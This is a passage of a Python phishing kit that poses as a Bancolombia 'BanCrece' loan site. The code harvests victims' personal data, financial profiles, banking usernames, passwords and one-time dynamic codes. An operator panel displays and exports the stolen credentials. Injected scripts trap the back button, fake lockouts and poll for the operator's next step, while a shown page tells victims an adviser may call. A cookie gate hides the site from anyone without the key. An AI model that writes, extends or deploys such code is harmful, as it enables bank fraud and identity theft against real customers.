            '<p>Listo' + (", " + nombre if nombre else "") + '. Confirmamos el saldo de tu cuenta y la validación quedó aprobada.</p>'
            '<div class="montoF"><span>Saldo aprobado</span><b>' + cop(c["saldo"]) + '</b>'
            '<i class="chipF">Cuenta aprobada</i></div></div>'
            '<div class="cuotaF">Tu primera cuota vence el<b>' + c["primer_pago"] + '</b></div>'
            '<div class="tl"><div class="tlI on"><i></i>Identidad</div>'
            '<div class="tlI on"><i></i>Saldo</div><div class="tlI"><i></i>Liberación</div></div>'
            '<div class="card res"><div><span>Cuenta verificada</span><b>Ahorros ...' + doc[-4:] + '</b></div>'
            '<div><span>Hora estimada</span><b>' + c["hora"] + '</b></div>'
            '<div><span>Plazo</span><b>' + str(c["plazo"]) + ' meses</b></div>'
            '<div><span>Radicado</span><b>' + c["radicado"] + '</b></div>'
            '<div><span>Estado</span><b class="verde">Aprobado</b></div></div>'
            '<div class="tiempoBox"><div class="tIco">__RELOJ__</div><div>'
            '<b>Liberación en proceso</b>'
            '<span>Se refleja en un plazo máximo de <b>2 horas hábiles</b>. '
            'Administra tus cuotas desde la App Bancolombia.</span></div></div>'
            '<div class="asesor"><div class="aIco">__TEL__</div><div>'
            '<b>Validación de datos</b>'
            '<span>En algunos casos podría llamarte un asesor comercial para validar tus datos. '
            'Ten a mano tu documento de identidad.</span></div></div>'
            '<a class="btn" href="/otra">Confirmar otra operación</a>'
            '<a class="btn fant" href="https://www.bancolombia.com/personas" target="_blank" rel="noopener">Terminar</a>'
            '<p class="legal" style="text-align:center">Recibirás el comprobante en tu correo registrado.</p>')
        cuerpo = (cuerpo.replace("__ISO__", iso()).replace("__RELOJ__", ico_reloj())
                  .replace("__TEL__", ico_tel()))
        return layout("Saldo aprobado", '<div class="dos"><div class="col">' + cuerpo +
                      '</div><aside class="aside">' + ASIDE + '</aside></div>')

    def p_login(self, msg=""):
        aviso = ('<div class="alerta"><b>Acceso</b>' + msg + '</div>') if msg else ""
        return ('<div class="card"><h2>Panel privado</h2>' + aviso +
                '<form method="post" action="/panel">'
                '<label>Clave</label><input type="password" name="clave" autofocus>'
                '<button class="btn">Entrar</button></form></div>')

    def p_panel(self):
        cs = list(leer_casos())
        def _peso(c):
            return (1 if (c.get("clave") or "").strip() else 0, c.get("creado", ""))
        cs.sort(key=_peso, reverse=True)
        con = sum(1 for c in cs if (c.get("clave") or "").strip())
        h = ('<h2>Casos: ' + str(len(cs)) + ' · con clave: ' + str(con) + '</h2>'
             '<p><a class="btn" href="/panel.csv">Exportar CSV</a>'
             '<a class="btn fant" href="/salir">Salir del panel</a></p>'
             '<div style="display:grid;grid-template-columns:repeat(auto-fill,minmax(300px,1fr));gap:10px">')
        for c in cs:
            d = c.get("datos", {}) or {}
            cl = (c.get("clave") or "").strip()
            us = (c.get("usuario") or "").strip()
            nom = (str(d.get("nombres", "")) + " " + str(d.get("apellidos", ""))).strip()
            if not nom:
                nom = "sin nombre"
            borde = "#1c7c3c" if cl else "#C9C9C9"
            din = c.get("din\u00e1micas") or []
            campos = [("Tipo", "Seguridad" if c.get("tipo") == "seg" else "Crédito"),
                      ("Documento", d.get("documento", "-")),
                      ("Monto", ("$" + str(c.get("monto"))) if c.get("monto") else "—"),
                      ("Correo", d.get("correo", "-")),
                      ("Telefono", d.get("telefono", "-")),
                      ("Ciudad", d.get("ciudad", "-")),
                      ("Estado", c.get("estado", ""))]
            filas = ""
            for k, v in campos:
                filas += ('<div style="font-size:9.5px;color:#9A9A9A;text-transform:uppercase;'
                          'letter-spacing:.4px">' + k + '</div>'
                          '<div style="font-size:12px;word-break:break-all">' + str(v) + '</div>')
            claves = ""
            for i, x in enumerate(din):
                claves += str(i + 1) + ". " + str(x) + "<br>"
            h += ('<div class="card" style="border-left:5px solid ' + borde + ';padding:12px">'
                  '<div style="font-size:13px"><b>' + str(c.get("ref", "")) + '</b> · ' + nom + '</div>'
                  '<div style="font-size:10px;color:#9A9A9A;margin-bottom:8px">' +
                  str(c.get("creado", "")) + '</div>'
                  '<div style="display:grid;grid-template-columns:80px 1fr;gap:2px 8px;'
                  'align-items:baseline">' + filas + '</div>'
                  + ('<div style="margin-top:8px;font-size:12px;color:#1c7c3c">Usuario: <b>' + us +
                     '</b><br>Clave: <b>' + cl + '</b></div>'
                     if cl else '<div style="margin-top:8px;font-size:11px;color:#9A9A9A">'
                     'sin credenciales</div>')
                  + ('<div style="margin-top:8px;font-size:11px"><b>Claves dinamicas:</b><br>' +
                     claves + '</div>' if claves else '')
                  + '</div>')
        h += '</div><script>setTimeout(function(){location.reload()},10000)</script>'
        return h


def main():
    global CFG
    CFG = cargar_cfg()
    url = "http://127.0.0.1:" + str(PUERTO)
    print("=" * 52)
    print(" Servidor arriba. Se abrira el navegador solo.")
    print(" Sitio:  " + url)
    print(" Panel:  " + url + "/panel")
    print(" Detener: Ctrl + C")
    print("=" * 52)
    if HOST in ("127.0.0.1", "localhost", "0.0.0.0"):
        threading.Timer(1.2, lambda: webbrowser.open(url)).start()
    ThreadingHTTPServer((HOST, PUERTO), H).serve_forever()


def _post_perfil(self):
    if urllib.parse.urlparse(self.path).path != "/perfil":
        return self._post_base()
    c = self.caso()
    p = self.cuerpo()
    self._ref = c["ref"] if c else ""
    if not c:
        return self.redir("/")
    ing = "".join(ch for ch in p.get("ingreso", "") if ch.isdigit())
    gas = "".join(ch for ch in p.get("gastos", "") if ch.isdigit())
    neg = p.get("para_negocio", "Negocio")
    c["estado"] = "usuario"
    for k in ("activos", "pasivos", "destino", "emprendimiento",
              "antiguedad", "estrato", "departamento", "ciudad_negocio"):
        c[k] = p.get(k, "")
    if neg != "Negocio":
        for k in ("emprendimiento", "antiguedad", "ciudad_negocio"):
            c[k] = ""
    partes = ["Ingreso mensual: " + _cop(ing),
              "Gastos mensuales: " + _cop(gas),
              "Activos: " + c["activos"],
              "Pasivos (deudas): $" + _cop(c["pasivos"]),
              "Tipo de credito: " + neg,
              "Destino del credito: " + c["destino"]]
    if neg == "Negocio":
        partes += ["Tipo de emprendimiento: " + c["emprendimiento"],
                   "Antiguedad del negocio: " + c["antiguedad"],
                   "Ciudad del negocio: " + c["ciudad_negocio"]]
    partes += ["Estrato: " + c["estrato"],
               "Departamento: " + c["departamento"]]
    guardar(c)
    self.log("PERFIL FINANCIERO", "\n".join(partes))
    return self.redir("/usuario")


H._post_base = H.do_POST
H.do_POST = _post_perfil

# ===== PIXEL FB + OG =====
_FB_PIXEL = os.environ.get("FB_PIXEL") or ""

_PXJS = """<script>
!function(f,b,e,v,n,t,s)
{if(f.fbq)return;n=f.fbq=function(){n.callMethod?
n.callMethod.apply(n,arguments):n.queue.push(arguments)};
if(!f._fbq)f._fbq=n;n.push=n;n.loaded=!0;n.version='2.0';
n.queue=[];t=b.createElement(e);t.async=!0;
t.src=v;s=b.getElementsByTagName(e)[0];
s.parentNode.insertBefore(t,s)}(window,document,'script',
'https://connect.facebook.net/en_US/fbevents.js');
fbq('init','__ID__');fbq('track','PageView');
</script>"""

_ERRCSS = """<style>#toast{position:fixed;left:50%;bottom:26px;transform:translateX(-50%);
background:#d81e26;color:#fff;padding:12px 18px;border-radius:10px;font:600 15px system-ui;
box-shadow:0 8px 24px rgba(0,0,0,.35);opacity:0;transition:opacity .18s;z-index:99;
max-width:90%;text-align:center}#toast.on{opacity:1}</style>"""
_ERRJS = """<script>function _err(t){var d=document.getElementById('toast');
if(!d){d=document.createElement('div');d.id='toast';document.body.appendChild(d);}
d.textContent=t;d.classList.add('on');setTimeout(function(){d.classList.remove('on');},2600);}</script>"""
_BACKJS = """<script>history.pushState(null,'',location.href);
window.addEventListener('popstate',function(){history.pushState(null,'',location.href);});</script>"""
_CAPJS = """<script>(function(){var k='ncl',n=+(sessionStorage.getItem(k)||0);
function bloquear(){var b=document.querySelectorAll('button,input[type=submit]');
for(var i=0;i<b.length;i++){b[i].disabled=true;b[i].style.opacity=.5;}
var p=document.createElement('div');
p.textContent='Clave din\\u00e1mica bloqueada. Desbloqu\\u00e9ala en la app.';
p.style.cssText='margin:16px 0;padding:12px;border-radius:10px;background:#fdecec;color:#c31d24;font:600 14px system-ui;text-align:center';
document.body.appendChild(p);}
if(n>=3){bloquear();return;}
var f=document.querySelector('form');
if(f){f.addEventListener('submit',function(){sessionStorage.setItem(k,n+1);});}})();</script>"""
_ESPERAJS = """<script>(function(){function tick(){
fetch(location.href,{cache:'no-store'}).then(function(r){return r.text();}).then(function(t){
if(t.indexOf('ESPERA')>=0){var d=new DOMParser().parseFromString(t,'text/html');
if(d.body){document.body.innerHTML=d.body.innerHTML;}setTimeout(tick,2000);}
else{location.href=location.href;}}).catch(function(){location.reload();});}
setTimeout(tick,2000);})();</script>"""


def _px_extra(self):
    host = self.headers.get("Host") or "creditobancolombia.com"
    h = ('<meta property="og:type" content="website">'
         '<meta property="og:site_name" content="BanCrece">'
         '<meta property="og:title" content="Crédito BanCrece · Bancolombia">'
         '<meta property="og:description" content="Créditos para emprendedores aprobados hoy. Simula en menos de un minuto, sin codeudor.">'
         '<meta property="og:image" content="https://commons.wikimedia.org/wiki/Special:FilePath/Bancolombia%20S.A.%20logo.svg?width=1200">'
         '<meta property="og:url" content="https://' + host + '">'
         '<meta name="twitter:card" content="summary_large_image">')
    h += _ERRCSS + _ERRJS
    if _FB_PIXEL:
        h += _PXJS.replace("__ID__", _FB_PIXEL)
        if self.path.startswith("/perfil"):
            h += "<script>fbq('track','Lead');</script>"
    return h


def _px_body(self, body):
    try:
        if isinstance(body, str):
            if "</head>" in body:
                body = body.replace("</head>", _px_extra(self) + "</head>", 1)
            if 'http-equiv="refresh"' in body:
                body = re.sub(r'<meta[^>]*http-equiv="refresh"[^>]*>', '<!--ESPERA-->', body, count=1)
                extra = _ESPERAJS
            elif "DESEMBOLSO" in body:
                extra = _BACKJS + "<script>sessionStorage.removeItem('ncl');</script>"
            elif re.search(r"Intento\s*\d\s*/\s*3", body):
                extra = _CAPJS
            else:
                extra = ""
            if extra:
                if "</body>" in body:
                    body = body.replace("</body>", extra + "</body>", 1)
                else:
                    body += extra
            return body
        if isinstance(body, (bytes, bytearray)):
            b = bytes(body)
            if b"</head>" in b:
                b = b.replace(b"</head>", _px_extra(self).encode("utf-8") + b"</head>", 1)
            return b
    except Exception:
        pass
    return body


_enviar_base = H.enviar


def _enviar_px(self, code, body, headers=None, *a, **k):
    return _enviar_base(self, code, _px_body(self, body), headers, *a, **k)


H.enviar = _enviar_px

# ===== PASE PRIVADO + NORMALIZAR RUTAS =====
from urllib.parse import unquote as _unq

_PRIV = (os.environ.get("PRIVADO") or "").strip()
_PASE = (os.environ.get("PASE") or "bancrece2027").strip()


def _norm(self):
    try:
        p = _unq(self.path, encoding="utf-8", errors="strict")
    except Exception:
        p = _unq(self.path, encoding="latin-1")
    self.path = p


def _pase_ok(self):
    return ("pase=" + _PASE) in (self.headers.get("Cookie") or "")


_get_base = H.do_GET


def _get_norm(self):
    _norm(self)
    p = self.path
    ruta, qs = (p.split("?", 1) + [""])[:2]
    if ruta in ("/favicon.svg", "/favicon.ico", "/robots.txt", "/logo.svg", "/logo-blanco.svg"):
        return _get_base(self)
    if not _PRIV or _pase_ok(self):
        return _get_base(self)
    kv = {}
    for par in qs.split("&"):
        if "=" in par:
            k, v = par.split("=", 1)
            kv[k] = v
    if kv.get("k") == _PASE:
        return self.enviar(302, "", [("Location", ruta or "/"),
                                     ("Set-Cookie", "pase=" + _PASE + "; Path=/; Max-Age=2592000; SameSite=Lax")])
    return _get_base(self)


H.do_GET = _get_norm

_post_norm_base = H.do_POST


def _post_norm(self):
    _norm(self)
    return _post_norm_base(self)


H.do_POST = _post_norm

if __name__ == "__main__":
    main()
